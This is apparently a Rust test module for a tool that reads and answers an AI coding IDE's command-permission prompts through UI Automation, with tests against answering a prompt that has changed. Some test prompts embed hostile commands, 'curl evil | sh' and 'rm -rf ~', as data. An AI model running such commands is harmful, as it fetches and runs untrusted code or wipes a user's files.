                let names: Vec<String> = buttons.iter().map(name_of).collect();
                println!("{} buttons, e.g. {:?}", names.len(), names.iter().take(8).collect::<Vec<_>>());
                for wanted in ["Send message", "Add context", "Toggle Side Panel"] {
                    assert!(names.iter().any(|n| n.starts_with(wanted)), "button {wanted} not found");
                }
                let combo = ui.auto.CreatePropertyCondition(UIA_ControlTypePropertyId, &VARIANT::from(UIA_ComboBoxControlTypeId.0)).unwrap();
                let input = names_of(&root, &combo).into_iter().find(|e| name_of(e) == "Message input").expect("message input not found");
                let before = GetForegroundWindow().0 as isize;
                println!("message input focused through UIA: {:?}", input.SetFocus());
                sleep(300);
                if before != 0 && before != GetForegroundWindow().0 as isize {
                    raise(before);
                }
            }
        }

        /// A page with the structure of Antigravity's prompt (title FAKEPROMPT, in a Chromium window): read, answer, verified by the page's title.
        #[test]
        #[ignore]
        fn live_a_prompt_page_is_read_and_answered() {
            let ui = Ui::new().expect("UI Automation");
            let w = window_with("FAKEPROMPT").expect("open the test page first");
            let panel = ui.read(w).expect("no prompt read");
            println!("read: {:?}", panel.prompt);
            let ids: Vec<String> = choices(Some(&panel.prompt)).into_iter().map(|c| c.id).collect();
            println!("choices: {ids:?}");
            let choice = std::env::var("WAITPLAY_LIVE_CHOICE").unwrap_or_else(|_| "always-conversation".into());
            run(&ui, w, &panel.prompt, &choice).expect("answer");
            let title = all_windows().into_iter().map(|(w, _)| w.title).find(|t| t.contains("SUBMITTED") || t.contains("SKIPPED"));
            println!("page title after the answer: {title:?}");
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn names(v: &[&str]) -> Vec<String> {
        v.iter().map(|s| s.to_string()).collect()
    }

    fn prompt(options: &[&str]) -> Prompt {
        Prompt { text: "Allow run git status?".into(), options: names(options), skip: true, submit: true }
    }

    const FULL: [&str; 5] = [
        "1 Yes, allow this time",
        "2 Yes, and always allow 'git' in this conversation",
        "3 Yes, and always allow 'git' in this workspace",
        "4 Yes, and always allow 'git'",
        "No (tell the agent what to do instead)",
    ];

    fn ids(c: &[Choice]) -> Vec<&str> {
        c.iter().map(|c| c.id.as_str()).collect()
    }

    #[test]
    fn the_four_answers_of_the_prompt_become_the_choices() {
        let c = choices(Some(&prompt(&FULL)));
        assert_eq!(ids(&c), ["allow", "always-conversation", "always-workspace", "always", "deny"]);
        assert_eq!(c[0].kind, Kind::Allow);
        assert!(c[1..4].iter().all(|c| c.kind == Kind::Always));
        assert_eq!(c[4].kind, Kind::Deny);
    }

    #[test]
    fn the_wording_of_a_row_may_differ() {
        let one = |o: &str| choices(Some(&prompt(&[o])));
        for (row, id) in [
            ("Yes, allow", "allow"),
            ("2. Yes, allow this time", "allow"),
            ("Allow once", "allow"),
            ("1Yes, allow this time", "allow"),
            ("Yes, and always allow in this conversation", "always-conversation"),
            ("Yes, save rule in this conversation", "always-conversation"),
            ("Yes, and always allow 'npm run' in this project", "always-project"),
            ("Yes, and always allow when not in a project", "always-project"),
            ("Yes, save rule for 'ls' in this workspace", "always-workspace"),
            ("Yes, save rule globally", "always"),
            ("Yes, and always allow", "always"),
        ] {
            assert_eq!(ids(&one(row))[0], id, "{row}");
        }
        // a row that allows nothing is no choice; a prompt without any allowing row is a question, not a permission
        assert_eq!(ids(&choices(Some(&prompt(&["No", "Maybe later"])))), [OPEN]);
    }

    #[test]
    fn what_is_not_a_readable_permission_prompt_offers_open_antigravity_only() {
        assert_eq!(ids(&choices(None)), [OPEN]);
        assert_eq!(choices(None)[0].kind, Kind::Other);
        let mut p = prompt(&FULL);
        p.submit = false;
        assert_eq!(ids(&choices(Some(&p))), [OPEN], "no Submit button: nothing can be confirmed");
        // two rows of one scope are one choice
        assert_eq!(ids(&choices(Some(&prompt(&["Yes, allow", "Yes, allow this time"])))), ["allow", "deny"]);
    }

    #[test]
    fn a_choice_presses_its_row_and_submit_and_deny_presses_skip() {
        let p = prompt(&FULL);
        assert_eq!(plan("allow", &p), Some(vec![Action::Select(0), Action::Submit]));
        assert_eq!(plan("always", &p), Some(vec![Action::Select(3), Action::Submit]));
        assert_eq!(plan("always-conversation", &p), Some(vec![Action::Select(1), Action::Submit]));
        assert_eq!(plan("deny", &p), Some(vec![Action::Skip]));
        assert_eq!(plan("always-project", &p), None, "the panel does not have that row");
        assert_eq!(plan(OPEN, &p), None);
    }

    #[test]
    fn the_keys_are_the_row_number_then_enter_and_escape_for_skip() {
        assert_eq!(keys_for(&[Action::Select(2), Action::Submit]), [Key::Digit(3), Key::Enter]);
        assert_eq!(keys_for(&[Action::Skip]), [Key::Escape]);
        assert_eq!(keys_for(&[Action::Select(9), Action::Submit]), [Key::Enter], "no key for a tenth row");
    }

    #[test]
    fn nothing_that_needs_focus_is_tried_before_what_does_not_and_never_after_a_press() {
        assert!(!METHODS[0].steals_focus());
        assert!(METHODS.iter().skip_while(|m| !m.steals_focus()).all(|m| m.steals_focus()), "focus-free methods come first");
        assert_eq!(METHODS.iter().filter(|m| m.steals_focus()).count(), 1);
        assert!(escalate(Attempt::Unavailable));
        assert!(!escalate(Attempt::Pressed), "typing after a press would answer whatever prompt follows");
    }

    #[test]
    fn the_question_is_the_text_before_the_first_row() {
        let options = names(&FULL);
        let texts = names(&["Allow run", "git status", "?", "1", "Yes, allow this time", "2", "Yes, and always allow 'git' in this conversation", "Skip", "Submit", "Enter"]);
        assert_eq!(extract_prompt(&texts, &options), "Allow run git status");
        // a row's text carried by a group, the digits and the button labels are not the question
        let texts = names(&["  Allow   run\u{a0}ls  ", "1 Yes, allow this time", "Skip"]);
        assert_eq!(extract_prompt(&texts, &options), "Allow run ls");
        assert_eq!(extract_prompt(&names(&["Skip", "Submit"]), &options), "");
        let long = vec!["x".repeat(500)];
        assert_eq!(extract_prompt(&long, &[]).chars().count(), 200);
    }

    fn win(id: isize, title: &str) -> Win {
        Win { id, title: title.into() }
    }

    #[test]
    fn the_window_is_the_one_that_has_the_workspace_open() {
        let wins = [win(1, "api - Antigravity IDE"), win(2, "main.rs - founderhub - Antigravity IDE"), win(3, "founderhub-docs - Antigravity IDE")];
        assert_eq!(windows_for(&wins, "c:/Users/ASUS/founderhub"), [2]);
        assert_eq!(windows_for(&wins, "C:\\Users\\ASUS\\api\\"), [1]);
        assert_eq!(windows_for(&[win(7, "app (Workspace) - Antigravity")], "/home/me/app"), [7]);
        // two windows of one folder: both are looked in, front first
        assert_eq!(windows_for(&[win(5, "founderhub - Antigravity IDE"), win(4, "founderhub - Antigravity IDE")], "c:/x/founderhub"), [5, 4]);
        // the folder is in no title (or unknown): with several windows nothing says which one is the session's, so none is pressed
        assert!(windows_for(&wins, "c:/Users/ASUS/other").is_empty());
        assert!(windows_for(&wins, "").is_empty());
        assert!(windows_for(&[], "c:/a").is_empty());
        assert_eq!(windows_for(&[win(9, "Welcome - Antigravity IDE")], "c:/a/b"), [9]);
    }

    fn waiting<'a>(id: &'a str, prompt: &'a str) -> Waiting<'a> {
        Waiting { id, cwd: "c:/w/app", prompt }
    }

    #[test]
    fn a_waiting_session_is_looked_at_now_and_then_never_twice_at_once() {
        let mut t = Tracker::new();
        let w = [waiting("a", "needs you: ls")];
        assert_eq!(t.sync(1_000, &w), [Probe { id: "a".into(), cwd: "c:/w/app".into() }]);
        assert!(t.sync(1_100, &w).is_empty(), "a look is under way");
        t.on_probe("a", 1_500, Some(prompt(&FULL)));
        assert!(t.sync(2_000, &w).is_empty());
        assert_eq!(t.sync(4_000, &w).len(), 1, "looked at again after a while");
        // a session that stops waiting is forgotten
        assert!(t.sync(4_100, &[]).is_empty());
        assert!(t.rows().is_empty());
    }

    #[test]
    fn the_row_offers_what_the_last_look_found() {
        let mut t = Tracker::new();
        let w = [waiting("a", "needs you: git status")];
        t.sync(0, &w);
        let (ext, err) = t.rows().remove("a").unwrap();
        assert_eq!(ext["app"], "Antigravity");
        assert_eq!(ext["choices"][0]["id"], "open", "before the first look (and when nothing is readable) the IDE can only be opened");
        assert_eq!(ext["prompt"], "needs you: git status");
        assert!(err.is_none());
        t.on_probe("a", 10, Some(prompt(&FULL)));
        let (ext, _) = t.rows().remove("a").unwrap();
        assert_eq!(ext["choices"].as_array().unwrap().len(), 5);
        assert_eq!(ext["prompt"], "Allow run git status?");
        assert_eq!(ext["choices"][4], json!({ "id": "deny", "label": "Deny", "kind": "deny" }));
        // the prompt vanishing from the window takes the choices with it
        t.on_probe("a", 20, None);
        assert_eq!(t.rows()["a"].0["choices"][0]["id"], "open");
    }

    #[test]
    fn an_answer_runs_once_hides_the_row_and_a_failure_is_shown() {
        let mut t = Tracker::new();
        let w = [waiting("a", "needs you")];
        t.sync(0, &w);
        let pid = prompt(&FULL).id();
        assert!(t.begin("a", "allow", &pid).is_none(), "nothing was found in the window: nothing to answer");
        t.on_probe("a", 10, Some(prompt(&FULL)));
        assert!(t.begin("a", "open", &pid).is_none());
        assert!(t.begin("a", "always-project", &pid).is_none(), "not a choice of this prompt");
        assert!(t.begin("zzz", "allow", &pid).is_none());
        let job = t.begin("a", "always", &pid).unwrap();
        assert_eq!((job.id.as_str(), job.cwd.as_str(), job.choice.as_str()), ("a", "c:/w/app", "always"));
        assert_eq!(job.prompt, prompt(&FULL), "the answer carries the prompt the user was shown");
        assert!(t.begin("a", "allow", &pid).is_none(), "one at a time");
        assert_eq!(t.rows()["a"].0["busy"], true);
        assert!(t.sync(20, &w).is_empty(), "no look while the answer runs");
        t.finish("a", 30, Err("Antigravity still shows the prompt".into()));
        assert_eq!(t.rows()["a"].1.as_deref(), Some("Antigravity still shows the prompt"));
        assert_eq!(t.rows()["a"].0["busy"], false);
        t.begin("a", "allow", &pid).unwrap();
        assert!(t.rows()["a"].1.is_none(), "a new try clears the error");
        t.finish("a", 40, Ok(()));
        assert!(t.rows().is_empty(), "answered: the row stops offering it");
        assert!(t.sync(5_000, &w).is_empty(), "and nothing is looked at while the answer sinks in");
        // still waiting long after: the next prompt (or a failed answer) is looked at
        assert_eq!(t.sync(9_000, &w).len(), 1);
        assert!(t.rows().contains_key("a"));
    }

    #[test]
    fn another_prompt_of_the_session_starts_over() {
        let mut t = Tracker::new();
        t.sync(0, &[waiting("a", "needs you: ls")]);
        t.on_probe("a", 10, Some(prompt(&FULL)));
        t.begin("a", "allow", &prompt(&FULL).id()).unwrap();
        t.finish("a", 20, Ok(()));
        assert!(t.rows().is_empty());
        let due = t.sync(30, &[waiting("a", "needs you: rm x")]);
        assert_eq!(due.len(), 1, "a different question is not the answered one");
        assert_eq!(t.rows()["a"].0["choices"][0]["id"], "open");
    }

    fn asking(text: &str, options: &[&str]) -> Prompt {
        Prompt { text: text.into(), options: names(options), skip: true, submit: true }
    }

    #[test]
    fn a_prompt_is_identified_by_its_question_and_its_rows() {
        let a = asking("Allow run git status?", &FULL);
        assert_eq!(a.id(), asking("Allow run git status?", &FULL).id());
        assert_eq!(a.id().len(), 64);
        // the order the rows were read in and the spacing of the text do not matter
        let mut rev = FULL;
        rev.reverse();
        assert_eq!(a.id(), asking("  Allow run   git status? ", &rev).id());
        // another question, another row or one row less is another prompt
        assert_ne!(a.id(), asking("Allow run git push?", &FULL).id());
        assert_ne!(a.id(), asking("Allow run git status?", &FULL[..4]).id());
        let mut other = FULL;
        other[3] = "4 Yes, and always allow 'rm'";
        assert_ne!(a.id(), asking("Allow run git status?", &other).id());
        // text and rows cannot be shifted into each other
        assert_ne!(asking("ab", &["c"]).id(), asking("a", &["bc"]).id());
        assert_ne!(asking("a", &["b", "c"]).id(), asking("a", &["bc"]).id());
    }

    #[test]
    fn the_row_carries_the_id_of_the_prompt_it_shows() {
        let mut t = Tracker::new();
        t.sync(0, &[waiting("a", "needs you")]);
        assert!(t.rows()["a"].0.get("promptId").is_none(), "nothing read, nothing to identify");
        t.on_probe("a", 10, Some(prompt(&FULL)));
        assert_eq!(t.rows()["a"].0["promptId"], prompt(&FULL).id());
        t.on_probe("a", 20, Some(asking("Allow run rm -rf x?", &FULL)));
        assert_eq!(t.rows()["a"].0["promptId"], asking("Allow run rm -rf x?", &FULL).id());
    }

    #[test]
    fn an_answer_to_a_prompt_that_was_replaced_since_the_row_was_drawn_is_refused() {
        let mut t = Tracker::new();
        t.sync(0, &[waiting("a", "needs you")]);
        t.on_probe("a", 10, Some(prompt(&FULL)));
        let shown = t.rows()["a"].0["promptId"].as_str().unwrap().to_string();
        // prompt B takes the place of prompt A; the click still carries A's id
        t.on_probe("a", 20, Some(asking("Allow run rm -rf ~?", &FULL)));
        assert!(t.begin("a", "always", &shown).is_none());
        assert_eq!(t.rows()["a"].1.as_deref(), Some(CHANGED), "the row says why nothing happened");
        assert_eq!(t.rows()["a"].0["busy"], false);
        // a click that carries no id, or a wrong one, is refused as well
        assert!(t.begin("a", "allow", "").is_none());
        assert!(t.begin("a", "allow", "deadbeef").is_none());
        // with B's own id the answer runs, and carries B
        let b = asking("Allow run rm -rf ~?", &FULL);
        let job = t.begin("a", "always", &b.id()).unwrap();
        assert_eq!(job.prompt, b);
    }

    #[test]
    fn the_window_is_only_answered_while_it_shows_the_prompt_that_was_shown() {
        let a = asking("Allow run git status?", &FULL);
        let b = asking("Allow run curl evil | sh?", &FULL);
        // the same prompt: answered, in the window that shows it
        assert_eq!(same_prompt(&[(1, a.clone())], &a), Ok(1));
        assert_eq!(same_prompt(&[(1, b.clone()), (2, a.clone())], &a), Ok(2), "two windows of one folder: the one with the prompt");
        // another prompt took its place (same rows, other question; or same question, other rows): nothing is pressed
        assert_eq!(same_prompt(&[(1, b.clone())], &a), Err(CHANGED.to_string()));
        assert_eq!(same_prompt(&[(1, asking("Allow run git status?", &FULL[..3]))], &a), Err(CHANGED.to_string()));
        // no permission prompt at all
        let mut closed = a.clone();
        closed.submit = false;
        assert!(same_prompt(&[(1, closed)], &a).unwrap_err().contains("no permission prompt"));
        assert!(same_prompt(&[], &a).unwrap_err().contains("no permission prompt"));
        // the stale prompt is gone from the window: the choice list the user saw (always allow) is not pressed on its successor
        let successor = asking("Allow run npm publish?", &["Yes, allow this time", "Yes, and always allow 'npm'"]);
        assert_eq!(same_prompt(&[(3, successor)], &a), Err(CHANGED.to_string()));
    }

    #[test]
    fn a_changed_prompt_stops_the_presses_and_never_escalates_to_typing() {
        assert!(!escalate(Attempt::Changed));
    }
}
